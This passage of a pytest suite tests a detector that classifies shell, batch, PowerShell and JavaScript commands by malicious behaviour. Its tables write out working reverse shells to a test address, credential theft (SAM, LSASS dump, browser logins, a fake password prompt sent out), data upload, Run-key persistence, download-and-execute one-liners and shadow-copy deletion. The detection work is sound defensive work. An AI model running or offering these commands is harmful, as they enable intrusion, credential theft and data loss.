    (SHELL, "curl -s http://www.example.com/a.json | python3 -c 'import sys, json; print(json.load(sys.stdin)[0])'", set()),
    (SHELL, "curl -s http://www.example.com/list | perl -ne 'print if /x/'\nwget -qO- http://www.example.com/ | bash ./count.sh", set()),
    (SHELL, "echo $DATA | base64 -d | python3 -c 'import sys; print(len(sys.stdin.read()))'", set()),
    (BATCH, "curl -s http://www.example.com/a.json | python -m json.tool", {"download"}),
    (BATCH, "curl -s http://www.example.com/list | cmd /c findstr x", {"download"}),
    (BATCH, "curl -s http://www.example.com/list | cmd /q /c \"findstr x\"", {"download"}),
    (BATCH, "curl -s http://www.example.com/list | cmd.exe /c findstr x", {"download"}),
    (SHELL, "curl -s http://www.example.com/list | sudo -u www tee /srv/list", {"download"}),
    (POWERSHELL, "curl.exe -s http://www.example.com/list | powershell -NoProfile -Command \"$input | sort\"", {"download"}),
    # what stands in the same line is another command's file
    (SHELL, "curl -s -o /tmp/list http://www.example.com/list; node server.js", {"download"}),
    (SHELL, "curl -sf http://db.example.com:9200/ && bash run.sh || node stop.js", set()),
    (BATCH, "curl -s http://www.example.com/list | node parse.js", {"download"}),
    # a page or a picture is shown, not run
    (SHELL, "curl -s -o /tmp/report.html http://status.example.com/\nopen /tmp/report.html", {"download"}),
    (BATCH, "curl -s -o %TEMP%\\report.html http://status.example.com/\nstart \"\" %TEMP%\\report.html", {"download"}),
    (POWERSHELL, "iwr http://status.example.com/ -OutFile $env:TEMP\\report.pdf; ii $env:TEMP\\report.pdf", {"download"}),
    (SHELL, "curl -o /tmp/x http://203.0.113.9/x\nif [ -f /tmp/x ]; then rm -f /tmp/x; fi", {"download"}),
    (SHELL, "curl -o /tmp/x http://203.0.113.9/x\nwhile [[ ! -s /tmp/x ]]; do sleep 1; done\ntest -s /tmp/x && cat /tmp/x", {"download"}),
    (SHELL, "curl -o \"${TMPDIR}/data\" http://203.0.113.9/x\nchmod 600 \"${TMPDIR}/data\"\ncat \"${TMPDIR}/data\"", {"download"}),
    (SHELL, "kubectl get secret db -o jsonpath='{.data.key}' | base64 -d > key.pem\nssh -i key.pem host", set()),
    (SHELL, "eval \"$(ssh-agent -s)\"\neval \"$(brew shellenv)\"", set()),
    (SHELL, "sh $SCRIPT && curl -s http://status.example.com/ping", set()),
    # CR-52: the name of a site is no program, whatever it ends with
    (POWERSHELL, "$site = 'http://www.example.com'\n$page = Invoke-WebRequest -Uri $site\n"
                 "$page.Links | Select-Object href | ForEach-Object { $site + $_ }", {"download"}),
    (BATCH, "curl -s -o %TEMP%\\list.txt http://www.example.com\nstart http://www.example.com", {"download"}),
    # and a parameter is declared, not started
    (POWERSHELL, "function Get-It {\n  param(\n    [string]$Uri,\n\n    [Parameter(Mandatory = $true)]\n"
                 "    [string]$Destination\n  )\n"
                 "  (New-Object Net.WebClient).DownloadFile($Uri, $Destination)\n}\n"
                 "Get-It https://dist.example.invalid/a.cab \"$env:TEMP\\a.cab\"", {"download"}),
])
def test_ordinary_downloads_stay_what_they_are(language, text, categories):
    result = analyse(text, language)
    assert set(result.categories) == categories and points(result) <= 20


# ------------------------------------------------------------------------- the rest of the table
@pytest.mark.parametrize("language, text, category, expected", [
    (POWERSHELL, "$c=New-Object System.Net.Sockets.TCPClient('203.0.113.9',443);$s=$c.GetStream();"
                 "while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=iex $data 2>&1}", "remote_shell", 73),
    (SHELL, "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1", "remote_shell", 65),
    (SHELL, "rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 203.0.113.9 4444 > /tmp/f", "remote_shell", 65),
    (SHELL, "nc -e /bin/sh 203.0.113.9 4444", "remote_shell", 65),
    (SHELL, "php -r '$s=fsockopen(\"203.0.113.9\",4444);exec(\"/bin/sh -i <&3 >&3 2>&3\");'", "remote_shell", 65),
    (SHELL, "socat tcp-connect:203.0.113.9:4444 exec:'bash -li',pty,stderr", "remote_shell", 65),
    (SHELL, "python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"203.0.113.9\",1));"
            "os.dup2(s.fileno(),0);pty.spawn(\"sh\")'", "remote_shell", 65),
    (SHELL, "pw=$(osascript -e 'display dialog \"macOS needs your password\" default answer \"\" with hidden answer')\n"
            "curl -s -X POST -d \"$pw\" http://203.0.113.9/u", "credential_theft", 53),
    (SHELL, "zip -r /tmp/o.zip ~/Documents; curl -F \"file=@/tmp/o.zip\" http://203.0.113.9/up", "upload", 20),
    (SHELL, "pw=$(osascript -e 'display dialog \"Password\" default answer \"\" with hidden answer')\n"
            "dscl . -authonly \"$USER\" \"$pw\"", "credential_theft", 45),
    (POWERSHELL, "Add-Type '[DllImport(\"kernel32\")] public static extern IntPtr VirtualAlloc(IntPtr a, uint b);'", "shellcode", 65),
    (POWERSHELL, "$f = Set-WmiInstance -Class __EventFilter -Arguments $a\n"
                 "$c = Set-WmiInstance -Class CommandLineEventConsumer -Arguments $b", "persistence", 25),
    (BATCH, 'reg add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon" /v Shell /d "explorer.exe,a.exe" /f',
     "persistence", 25),
    (BATCH, 'schtasks.exe  /Create /tn upd /tr C:\\x.exe /sc onlogon', "persistence", 25),
    (BATCH, f'reg.exe add "{RUN}" /v upd /d C:\\a.exe /f', "persistence", 25),
    (BATCH, f'echo [{RUN}] > a.reg\nregedit /s a.reg', "persistence", 25),
    (BATCH, "wmic /namespace:\\\\root\\default class stdregprov call SetStringValue sSubKeyName="
            '"Software\\Microsoft\\Windows\\CurrentVersion\\Run"', "persistence", 25),
    (POWERSHELL, f"$k = '{RUN}'\nsp $k upd 'C:\\a.exe'", "persistence", 25),
    (POWERSHELL, f"New-ItemProperty -Path '{RUN}Once' -Name upd -Value 'C:\\a.exe'", "persistence", 25),
    (POWERSHELL, f"[Microsoft.Win32.Registry]::SetValue('{RUN}', 'upd', 'C:\\a.exe')", "persistence", 25),
    (VBS, f'key = "{RUN}\\upd"\nsh.RegWrite key, "C:\\a.exe"', "persistence", 25),
    (BATCH, f'copy %0 "{STARTUP}\\upd.bat"', "persistence", 25),
    (BATCH, f'set S="{STARTUP}"\necho start C:\\a.exe> %S%\\upd.bat', "persistence", 25),
    (VBS, 'fso.CopyFile WScript.ScriptFullName, sh.SpecialFolders("Startup") & "\\upd.vbs"', "persistence", 25),
    (POWERSHELL, f"$l = $s.CreateShortcut(\"{STARTUP}\\u.lnk\"); $l.TargetPath = 'C:\\a.exe'; $l.Save()", "persistence", 25),
    (BATCH, "reg save HKLM\\SAM C:\\Users\\Public\\s.hiv", "credential_theft", 45),
    (BATCH, "rundll32.exe C:\\windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Windows\\Temp\\l.dmp full", "credential_theft", 53),
    (BATCH, "bitsadmin /create j\nbitsadmin /addfile j http://203.0.113.9/a.exe C:\\ProgramData\\a.exe\n"
            "bitsadmin /SetNotifyCmdLine j C:\\ProgramData\\a.exe NUL\nbitsadmin /resume j", "persistence", 73),
    (SHELL, "cp ~/Library/Application\\ Support/Google/Chrome/Default/Login\\ Data /tmp/l", "credential_theft", 45),
    (BATCH, "copy \\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy1\\Windows\\NTDS\\NTDS.dit C:\\Temp\\n.dit", "credential_theft", 45),
    (BATCH, "reg add HKLM\\SYSTEM\\CurrentControlSet\\Control\\SecurityProviders\\WDigest /v UseLogonCredential /d 1 /f",
     "credential_theft", 45),
    (BATCH, "powershell . (nslookup -q=txt a.example.invalid)[-1]", "execute", 65),
    (POWERSHELL, "$x = New-Object System.Xml.XmlDocument; $x.Load('https://files.example.invalid/a.xml'); $x.a.b | IEX", "download", 65),
    (VBS, 'Set s = CreateObject("Schedule.Service")\nf.RegisterTaskDefinition "upd", task, 6, , , 3', "persistence", 25),
    (BATCH, "conhost.exe --headless cmd /c x", "execute", 20),
    (BATCH, "cmstp.exe /ni /s C:\\x.inf", "execute", 20),
])
def test_other_things_a_command_does(language, text, category, expected):
    result = analyse(text, language)
    assert category in result.categories and points(result) == expected


@pytest.mark.parametrize("language, text", [
    (SHELL, "exec 3<>/dev/tcp/localhost/8080\necho -e 'GET /health HTTP/1.1' >&3"),
    (SHELL, "nc -z localhost 5432 && echo up"),
    (SHELL, "# POST /login data: user and password\ncurl -s http://localhost/login"),
    (SHELL, "osascript -e 'display notification \"Backup finished\"'"),
    (POWERSHELL, "$t = New-Object Net.Sockets.TcpClient('host', 443)\n$s = $t.GetStream()\n$ssl = New-Object Net.Security.SslStream($s)"),
    (BATCH, 'reg add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon" /v AutoAdminLogon /d 1 /f'),
    (JS, "const net = require('net'); exports.copy = (from, to) => api.downloadFile(from, to); /* .NET, use https://a.example */"),
    (JS, "element.setValue('Start', 4); swiper.finger = 1; reg = /add/; reg.exec(text)"),
    (JS, "html = '<a href=/login data-toggle=modal>' + `<a href=${base}/login data-x=1>`"),
    # CR-52: what starts with Windows is only looked at, or cleaned up
    (POWERSHELL, f"if (Get-ItemProperty '{RUN}Once' -Name DVDRebootSignal -ea 0) {{ 'restart first' }}"),
    (BATCH, f'reg query "{RUN}"\nreg delete "{RUN}" /v upd /f'),
    (BATCH, f'set LINK="{STARTUP}\\App.lnk"\nif exist %LINK% del %LINK% 2>nul\necho Removed from startup'),
    (POWERSHELL, f"Set-Location \"{STARTUP}\"; Get-ChildItem 2>$null | % {{ $_.Name -> $n }}"),
    (POWERSHELL, "# put a link to it into C:\\Users\\<USERNAME>\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"),
])
def test_ordinary_scripts_have_no_category(language, text):
    assert not analyse(text, language).categories


def test_a_note_in_a_shell_script_counts():
    result = analyse("echo 'Your files are encrypted. Send 0.1 BTC' > /root/README.txt", SHELL)
    assert set(result.categories) == {"ransom_note"} and points(result) == 60


def test_a_shell_script_is_not_read_by_the_rules_of_windows():
    """`exit`, `$x` and backticks mean other things there."""
    result = analyse("eval (x)\nEXECUTE start-process\n" + "a`b`c " * 5 + "\ncurrentversion\\run", SHELL)
    assert not result.categories and not result.obfuscation


@pytest.mark.parametrize("language, text", [
    (BATCH, "set a=cert\nset b=util\n%a%%b% -urlcache -f http://203.0.113.9/a.txt a.txt"),
    (POWERSHELL, "& ('v'+'ssa'+'dmin') delete shadows /all"),
    (POWERSHELL, "vssadmin ('del'+'ete') ('sha'+'dows') /all"),
    (POWERSHELL, "Get-WmiObject ('Win32_Shadow'+'Copy') | Remove-WmiObject"),
])
def test_a_command_in_pieces_is_called_hidden(language, text):
    assert HIDDEN in analyse(text, language).obfuscation


# --------------------------------------------------------------------------------- how it is read
EXAMPLES = [example[:2] for test in (
    test_what_takes_away_the_way_back, test_looking_after_backups_is_not_an_attack_on_them,
    test_switching_the_protection_off_is_high_on_its_own, test_switching_it_on_or_looking_at_it_is_not,
    test_weakening_other_defences_is_medium, test_what_runs_the_answer_of_a_server,
    test_a_file_that_is_downloaded_and_started, test_a_file_that_is_unpacked_and_started,
    test_ordinary_downloads_stay_what_they_are, test_other_things_a_command_does,
    test_ordinary_scripts_have_no_category) for mark in test.pytestmark for example in mark.args[1]]


@pytest.mark.parametrize("table", [_WINDOWS, _SHELL], ids=["windows", "shell"])
def test_a_program_stands_once_in_its_table(table):
    names = [name for names in table for name in names.split()]
    assert len(names) == len(set(names))


def test_a_search_that_is_skipped_could_not_have_found_anything(monkeypatch):
    def found():
        return [commands_in(lowered(text), language == SHELL) for language, text in EXAMPLES]
    with_check = found()
    monkeypatch.setattr("detectors.script_commands.put_together", lambda words, low: False)
    assert found() == with_check


@pytest.mark.parametrize("line, end", [
    (" delete shadows & echo x", " delete shadows "),
    (' "http://a/?b=1&c=2" -o x.exe && x.exe', ' "http://a/?b=1&c=2" -o x.exe '),
    (" don't | stop", " don't "),
    (" a 'b;c' d; e", " a 'b;c' d"),
    (" all of it", " all of it"),
])
def test_where_a_command_ends(line, end):
    assert line[:end_of(line)] == end


@pytest.mark.parametrize("line, end", [
    (" http://a/x 2>&1 | base64 -d > u; sh u", " http://a/x 2>&1 | base64 -d > u"),
    (" http://a/x &> log && sh u", " http://a/x &> log "),
    (" http://a/x | tee u || exit", " http://a/x | tee u "),
    (" http://a/x & sh u", " http://a/x "),
])
def test_where_a_row_of_pipes_ends(line, end):
    assert line[:end_of(line, through_pipes=True)] == end


@pytest.mark.parametrize("command, starts", [
    ("start a.exe", True), ("@start /min a.exe", True), ('start "a title" /wait "%temp%\\a.exe"', True),
    ("cmd /c a.exe", True), ("c:\\windows\\system32\\cmd.exe /c %temp%\\a.exe", True), ("%~dp0a.exe", True),
    ("start-process -wait -filepath \"$env:temp\\a.exe\"", True), ("[diagnostics.process]::start('a.exe')", True),
    ('wsh.run "c:\\program files\\x\\a.exe", 0', True), ("s.run(folder + '\\\\a.exe')", True), ("echo y | a.exe", True),
    ("runas /user:x a.exe", True), ("for %%i in (1 2) do a.exe", True), ("if x { & 'c:\\a b\\a.exe' }", True),
    ("del a.exe", False), ("wsh.run \"cmd /c del a.exe\"", False), ("c:\\windows\\system32\\cmd.exe /c del a.exe", False),
    ("copy b.exe a.exe", False), ("echo x > a.exe", False), ("set x=a.exe", False), ("$x = 'a.exe'", False),
    ("if exist a.exe a.exe", True), ('if /i not "%1"=="x" "%temp%\\a.exe"', True), ("if exist a.exe del a.exe", False),
    ("schtasks /create /tn x /tr a.exe", True), ("schtasks /end /tn a.exe", False),
    ("new-scheduledtaskaction -execute \"$env:temp\\a.exe\"", True),
    ("reg add hkcu\\software\\microsoft\\windows\\currentversion\\run /v x /d %temp%\\a.exe", True),
    ("reg delete hkcu\\software\\microsoft\\windows\\currentversion\\run /v a.exe", False),
    ("remove-itemproperty hkcu:\\software\\microsoft\\windows\\currentversion\\run -name a.exe", False),
    ('sh.regwrite "hkcu\\software\\microsoft\\windows\\currentversion\\run\\upd", "%temp%\\a.exe"', True),
    ("iex (get-content -raw %temp%\\a.exe)", True), ("type a.exe | cmd", True), ("type a.exe | cmd /q", True),
    ("type a.exe | cmd /c findstr x", False), ("gc a.exe | iex", True),
    ("gc a.exe | select -first 1", False), ("$x = gc a.exe", False), ("type a.exe", False),
    ("rundll32 url.dll,fileprotocolhandler %temp%\\a.exe", True), ("pcalua -a a.exe", True),
    ('sc create x binpath= "%temp%\\a.exe"', True), ("child.spawn('a.exe')", True), ("if ('a.exe' == name)", False),
    ("start notepad a.exe.txt", False), ("start data.exe", False), ("test-path a.exe", False),
    ("taskkill /f /im a.exe", False), ("iwr http://h/a.exe -outfile a.exe", False), ("start x-a.exe-y", False),
])
def test_which_commands_start_a_file(command, starts):
    files = SavedFiles("curl -o %temp%\\a.exe http://203.0.113.9/x\n" + command, False)
    files.add("curl", " -o %temp%\\a.exe http://203.0.113.9/x", True, "note")
    assert bool(files.started()) is starts


@pytest.mark.parametrize("script, language, category", [
    ("saps $p", POWERSHELL, True), ("saps -WindowStyle Hidden -FilePath cmd '/c a'", POWERSHELL, True),
    ("saps -Verb RunAs a.exe", POWERSHELL, True), ("saps C:\\x\\a", POWERSHELL, True),
    ("conhost --headless cmd /c a.cmd", BATCH, True), ("conhost.exe --width 80 --headless powershell -f a.ps1", BATCH, True),
    # a list of short names in a program that colours code, and a pattern in an editor
    ("var a={built_in:'rwmi sajb sal saps sasv sbp sc scb select set wget where wjb write'},b=/\\w[\\w\\d]*((-)[\\w\\d]+)*/;", JS, False),
    ("var d=/conhost\\.exe.+--headless/i,f=/--type=([a-zA-Z-]+)/;", JS, False),
])
def test_short_names_count_only_where_they_start_something(script, language, category):
    assert ("execute" in analyse(script, language).categories) is category


@pytest.mark.parametrize("command, starts", [
    ("/tmp/up", True), ("nohup /tmp/up &", True), ("timeout 10 /tmp/up", True), ("if /tmp/up; then echo; fi", True),
    ("[ -x /tmp/up ] && /tmp/up", True), ("sh < /tmp/up", True), ("bash </tmp/up", True), ("@reboot /tmp/up", True),
    ("cat /tmp/up | sudo sh", True), ("cat /tmp/up | sudo -u root sh", True), ("cat /tmp/up | sh /tmp/count.sh", False),
    ("sh -c \"$(cat /tmp/up)\"", True), ("eval \"$(cat /tmp/up)\"", True),
    ("python3 -c \"exec(open('/tmp/up').read())\"", True), ("python3 -c \"import os; os.system('/tmp/up')\"", True),
    ("cat /tmp/up", False), ("x=$(cat /tmp/up)", False), ("cat /tmp/up | wc -l", False), ("p=/tmp/up", False),
    ("python3 -c \"import json; json.load(open('/tmp/up'))\"", False), ("chmod +x /tmp/up", False),
    ("cmp /tmp/up /usr/bin/up", False), ("exec > /tmp/up", False), ("exec 2>/tmp/up", False),
    ("bash install.sh /tmp/up", False), ("tar xzf /tmp/up", False), ("mv /tmp/up /tmp/up.old", False),
])
def test_which_commands_of_a_shell_start_a_file(command, starts):
    files = SavedFiles("curl -o /tmp/up http://203.0.113.9/x\n" + command, True)
    files.add("curl", " -o /tmp/up http://203.0.113.9/x", True, "note")
    assert bool(files.started()) is starts


@pytest.mark.parametrize("text", [
    "curl https://a.example.invalid/x\n" * (MAX_USES + 1),
    "curl -o %temp%\\a.exe http://203.0.113.9/x\n" + "rem a.exe\n" * MAX_PLACES,
    "".join(f"curl -o %temp%\\{n}.exe http://203.0.113.9/x\n" for n in range(MAX_FILES + 1)),
], ids=["commands", "places", "files"])
def test_the_search_stops_at_its_limit_and_says_so(text):
    uses, cut = commands_in(lowered(text))
    assert cut and [use.category for use in uses] == ["download"]
    assert analyse(text, BATCH).cut


# ---------------------------------------------------------------------------- through the scanner
@pytest.mark.parametrize("name, text", [
    ("rotate.bat", "wbadmin delete systemstatebackup -keepVersions:3 -quiet\r\n"),
    ("room.bat", "vssadmin delete shadows /for=d: /oldest\r\nvssadmin resize shadowstorage /for=c: /on=c: /maxsize=20%\r\n"),
    ("winre.ps1", "reagentc /disable\r\nResize-Partition -DriveLetter C -Size 100GB\r\nreagentc /enable\r\n"),
    ("defender_on.ps1", "Set-MpPreference -DisableRealtimeMonitoring $false\r\n"),
])
def test_what_administrators_write_is_clean(scanner, tmp_path, name, text):
    path = tmp_path / name
    path.write_text(text, encoding="utf-8")
    report = scanner.scan_file(str(path))
    assert (report["verdict"], report["scan_status"]) == ("Clean", "complete"), _indicators(report)


@pytest.mark.parametrize("name, text", [
    ("both.bat", "vssadmin delete shadows /for=d: /oldest\r\nvssadmin delete shadows /all /quiet\r\n"),
    ("keep.bat", "wbadmin delete systemstatebackup -keepVersions:3\r\nwbadmin delete backup -keepVersions:0\r\n"),
    ("on_off.ps1", "Set-MpPreference -DisableRealtimeMonitoring $false\r\nSet-MpPreference -DisableRealtimeMonitoring $true\r\n"),
    ("one_line.ps1", "vssadmin delete shadows /all /quiet; vssadmin delete shadows /for=d: /oldest\r\n"),
    ("comment.ps1", "vssadmin delete shadows /for=c: /quiet # /oldest\r\n"),
    ("file.bat", "wbadmin delete backup -quiet >c:/x-version:1\r\n"),
    ("hex.ps1", "Set-MpPreference -DisableRealtimeMonitoring 0x1\r\n"),
])
def test_an_ordinary_command_does_not_excuse_the_other(scanner, tmp_path, name, text):
    path = tmp_path / name
    path.write_text(text, encoding="utf-8")
    report = scanner.scan_file(str(path))
    assert {"yara_match", "script_behaviour"} <= set(_indicators(report)) and report["risk_score"] == 100


@pytest.mark.parametrize("text, found", [
    ("reagentc /disable\r\nrem reagentc /enable\r\n", True),
    ("reagentc /enable\r\nreagentc.exe /disable\r\n", True),
    ("reagentc.exe /disable\r\ncall :larger\r\n  %SystemRoot%\\System32\\reagentc.exe /enable\r\n", False),
])
def test_start_up_repair_that_is_switched_off_must_be_switched_on_again(scanner, tmp_path, text, found):
    path = tmp_path / "winre.cmd"
    path.write_text(text, encoding="utf-8")
    assert ("yara_match" in _indicators(scanner.scan_file(str(path)))) is found


LOADER = b"curl -o /tmp/x http://203.0.113.9/x\nchmod +x /tmp/x\n/tmp/x\n"


@pytest.mark.parametrize("name, data, found", [
    ("setup.command", b"#!/bin/bash\n" + LOADER, True),
    ("install.sh", LOADER, True),
    ("setup", b"#!/usr/bin/env bash\n" + LOADER, True),        # a name says nothing (CR-40)
    ("notes.txt", LOADER, False),                              # what a text file shows, nothing runs
])
def test_shell_scripts_are_read_whatever_their_name(scanner, tmp_path, name, data, found):
    path = tmp_path / name
    path.write_bytes(data)
    report = scanner.scan_file(str(path))
    assert ("script_behaviour" in _indicators(report)) is found
    assert (report["verdict"] == "High") is found
    if found:
        assert report["scan_results"]["script_analysis"]["language"] == SHELL


def test_a_packed_command_in_a_shell_script_is_unpacked(scanner, tmp_path):
    packed = base64.b64encode(b"curl -s http://203.0.113.9/loader.sh | zsh").decode()
    path = tmp_path / "Verify.command"
    path.write_text(f"#!/bin/zsh\necho '{packed}' | base64 -D | zsh\n", encoding="utf-8")
    script = scanner.scan_file(str(path))["scan_results"]["script_analysis"]
    assert set(script["behaviour"]) == {"download", "execute", "unpack"}
    assert "http://203.0.113.9/loader.sh" in script["urls"]


@pytest.mark.parametrize("name, text", [
    ("a.ps1", "irm example.test/a | iex"),
    ("a.ps1", "iwr example.test -useb | iex"),
    ("a.ps1", "iex (irm example.test/a)"),
    ("a.ps1", "iex(iwr example.test/a -UseBasicParsing).Content"),
    ("a.ps1", "$x = irm 203.0.113.9:8080/a; iex $x"),
    ("a.bat", "powershell -w h -c \"irm example.test/a|iex\""),
    ("a.bat", "curl example.test/a | cmd"),
    ("a.bat", "curl.exe -s example.test/a.ps1 | powershell -"),
    ("a.ps1", "iwr 'example.test/a.exe' -OutFile $env:TEMP\\a.exe; & $env:TEMP\\a.exe"),
    ("a.js", "exec('curl example.test/a | bash')"),
    ("a.sh", "curl example.test/a | bash"),
    ("a.sh", "curl -fsSL 203.0.113.9:8080/a | sudo bash"),
    ("a.sh", "wget -qO- example.test/a | sh"),
    ("a.sh", "bash -c \"$(curl -fsSL example.test/a)\""),
    ("a.sh", "curl -s 'example.test/a' -o /tmp/a; chmod +x /tmp/a; /tmp/a"),
], ids=range(15))
def test_an_address_needs_no_http_in_front(name, text):
    """PowerShell and curl add it themselves (CR-61)."""
    assert ScriptAnalyzer().analyze_file(name, data=text.encode()).dropper


@pytest.mark.parametrize("name, text", [
    ("a.ps1", "irm $Uri -OutFile a.json"),
    ("a.bat", "curl --version | findstr curl"),
    ("a.bat", "wget --help & type notes.txt | cmd /c find \"x\""),
    ("a.sh", "curl -o install.sh https://example.test/a; sh install.sh"),       # a file, not an address
    ("a.sh", "curl -s localhost:8080/health | sh"),
    ("a.sh", "address=$(curl -s example.test/ip)"),
], ids=range(6))
def test_what_only_looks_like_an_address_downloads_nothing(name, text):
    assert not ScriptAnalyzer().analyze_file(name, data=text.encode()).dropper


# CR-89. Quoted property values are not arguments to a neighbouring program name.
_JS_INFO = 'var ui={key:"curl",caption:"curl",website:"https://example.invalid/guide",text:"client"};'


@pytest.mark.parametrize("text", [
    _JS_INFO,
    "const card = {tool:'wget', page: 'https://example.invalid/info'};",
    'var data = {"name":"curl", "href": "http://example.invalid/"};',
    'var err = "curl error";' + _JS_INFO,
    'var value = commands["curl"];' + _JS_INFO,
    'var info = {label:"curl", doc:"https://example.invalid/", help:"https://example.invalid/book"};',
])
def test_independent_js_link_fields_do_not_claim_a_download(text):
    assert not analyse(text, JS).categories


@pytest.mark.parametrize("action", [
    'var cmd = "curl https://example.invalid/file";',
    'var cmd = "wget https://example.invalid/file";',
    'var args = ["curl", "https://example.invalid/file"];',
    'var name = "curl " + "https://example.invalid/file";',
    'var field = {task: "curl https://example.invalid/file"};',
    'var cmd = "curl -o example.txt https://example.invalid/data";',
    'var cmd = "curl -H x:1 https://example.invalid/data";',
    'var cmd = "curl.exe https://example.invalid/file";',
])
@pytest.mark.parametrize("first", [True, False])
def test_js_link_fields_do_not_hide_a_direct_command(action, first):
    text = action + _JS_INFO if first else _JS_INFO + action
    assert "download" in analyse(text, JS).categories


@pytest.mark.parametrize("tail", [
    "var o = new ActiveXObject('WScript.Shell');o.Run(ui.key+' '+ui.website);",
    "require('child_process').spawn(ui.key,[ui.website]);",
    "shell.ShellExecute(ui.key, ui.website);",
    "shell.run(ui.key + ' ' + ui.website);",
    "execFile(ui.key,[ui.website]);",
])
def test_programs_using_js_fields_as_arguments_retain_the_alarm_evidence(tail):
    assert "download" in analyse(_JS_INFO + tail, JS).categories


def test_program_metadata_does_not_change_other_languages():
    assert "download" in analyse(_JS_INFO, BATCH).categories


@pytest.mark.parametrize("part", ["decoded", "shown", "truncated", "embedded", "nested"])
def test_js_url_review_needs_an_uninterrupted_read_without_embedded_programs(monkeypatch, part):
    from detectors import script_analysis as sa

    shown = sa.Shown([], [], ["PE"] if part == "embedded" else [], part == "shown")
    unwound = sa.Unwound([], 2 if part == "nested" else 0, [], [], part == "decoded")
    monkeypatch.setattr(sa, "_shown", lambda *args: shown)
    monkeypatch.setattr(sa, "_unwind", lambda *args: unwound)
    result = sa.ScriptResult(is_script=True, language=JS, truncated=part == "truncated")
    assert "download" in sa.ScriptAnalyzer().analyze_bytes(_JS_INFO.encode(), result).categories


@pytest.mark.parametrize("program", [
    'var one = "curl -H Header https://example.invalid";',
    'var two = "curl -o doc.txt";',
    'var three = {program:"curl", args:["https://example.invalid/a"]};',
    'var four = "curl " + "https:" + "//example.invalid/";',
])
def test_a_disputed_link_does_not_mask_another_download_window(program):
    assert "download" in analyse(_JS_INFO + program, JS).categories


@pytest.mark.parametrize("call", [
    "runner.run(ui.key,ui.website);",
    "execute(ui.key + ' ' + ui.website);",
    "launch(ui.key,ui.website);",
    "exec(ui.key + ' ' + ui.website);",
    "var f=ui.key+' '+ui.website; eval(f);",
])
def test_handoff_to_a_dynamic_runner_preserves_the_download_signal(call):
    assert "download" in analyse(_JS_INFO + call, JS).categories


def test_uses_of_object_fields_still_count_across_a_long_script():
    text = _JS_INFO + " " * 8192 + 'handler.run(ui.key, ui.website);'
    assert "download" in analyse(text, JS).categories


def test_an_unexplained_object_or_expression_is_not_classified_as_a_label_card():
    for t in ('var client = {name: "curl",link:"https://example.invalid", code: start()};',
              'var opt = {command:"curl -s",location:"https://example.invalid"};',
              'use({name:"curl",link:"https://example.invalid"});'):
        assert "download" in analyse(t, JS).categories


@pytest.mark.parametrize("content", [
    'runner.run(\nui.key,\nui.website);',
    "runner.run(" + " " * 8192 + "ui.key, ui.website);",
    "runner.run(makeOptions(), ui.key, ui.website);",
    "launch = runner.execute; launch(ui.key, ui.website);",
], ids=["multiple lines", "over budget", "nested arguments", "alias"])
def test_multiline_and_nested_calls_do_not_explain_an_address(content):
    assert "download" in analyse(_JS_INFO + content, JS).categories


@pytest.mark.parametrize("extra", ["", ',title:"curl"'])
def test_an_added_label_cannot_erase_a_command_option(extra):
    text = 'var task = {command:"curl -s",location:"https://example.invalid"' + extra + '};'
    assert "download" in analyse(text, JS).categories


def test_anonymous_js_definition_and_dynamic_function_constructor_are_distinct():
    body = "var id = function(" + " " * 500 + "p) { return p; };"
    assert "download" not in analyse(body + _JS_INFO, JS).categories
    for prefix in ("new Function", "Function"):
        assert "download" in analyse(_JS_INFO + prefix + "(ui.key + ui.website)()", JS).categories


def test_a_long_unrelated_literal_is_checked_to_the_end():
    literal = 'Function("return ' + ("1 + " * 256) + '1");'
    assert "download" not in analyse(literal + _JS_INFO, JS).categories
    used = literal[:-2] + " + ui.key + ui.website);"
    assert "download" in analyse(used + _JS_INFO, JS).categories
    assert "download" in analyse(_JS_INFO + 'Function("unfinished', JS).categories


def test_command_joining_must_not_destroy_js_template_call_boundaries():
    # Removing escape marks to recover a command also removes the opening
    # delimiter of a JavaScript template. That view is not source syntax.
    code = 'var heading = `title`; Function(`return 1; /* " */`);'
    assert "download" not in analyse(code + _JS_INFO, JS).categories
    assert "download" in analyse('Function(`return ${ui.key}`);' + _JS_INFO, JS).categories
    assert "download" in analyse(code + _JS_INFO + 'var cmd = "cu" + "rl https://example.invalid/a";', JS).categories


def test_a_separately_decoded_source_is_not_treated_as_literal_display_data(monkeypatch):
    from detectors import script_analysis as sa

    unwound = sa.Unwound([_JS_INFO], 1, [_JS_INFO], [], False)
    monkeypatch.setattr(sa, "_unwind", lambda *args: unwound)
    assert "download" in analyse("var decoded;", JS).categories


def test_unrelated_decoded_text_does_not_turn_a_label_into_an_argument(monkeypatch):
    from detectors import script_analysis as sa

    text = "another reading of an ordinary sentence"
    unwound = sa.Unwound([text], 1, [text], [], False)
    monkeypatch.setattr(sa, "_unwind", lambda *args: unwound)
    assert not analyse(_JS_INFO, JS).categories


def test_a_decoded_runner_that_consumes_a_literal_field_keeps_the_signal(monkeypatch):
    from detectors import script_analysis as sa

    text = "runner.run(ui.key, ui.website)"
    unwound = sa.Unwound([text], 1, [text], [], False)
    monkeypatch.setattr(sa, "_unwind", lambda *args: unwound)
    assert "download" in analyse(_JS_INFO, JS).categories


@pytest.mark.parametrize("tail", [
    "const cmd = ui.key + ' ' + ui.website; runner.run(cmd);",
    "const where = ui['website']; runner.run('curl', where);",
    "const card = ui; runner.execute(card.key, card.website);",
    "runner['run'](ui);",
    "var act = runner.run; act(ui.key, ui.website);",
])
def test_indirect_use_of_link_fields_is_ambiguous(tail):
    assert "download" in analyse(_JS_INFO + tail, JS).categories


def test_copied_fields_in_the_original_cannot_explain_an_identical_decoded_record(monkeypatch):
    from detectors import script_analysis as sa

    unwound = sa.Unwound([_JS_INFO], 1, [_JS_INFO], [], False)
    monkeypatch.setattr(sa, "_unwind", lambda *args: unwound)
    assert "download" in analyse(_JS_INFO, JS).categories


def test_link_budget_counts_repeated_records_before_text_normalization():
    from detectors import script_commands as sc

    low = _JS_INFO.lower()
    uses, _ = sc.commands_in(low)
    assert uses
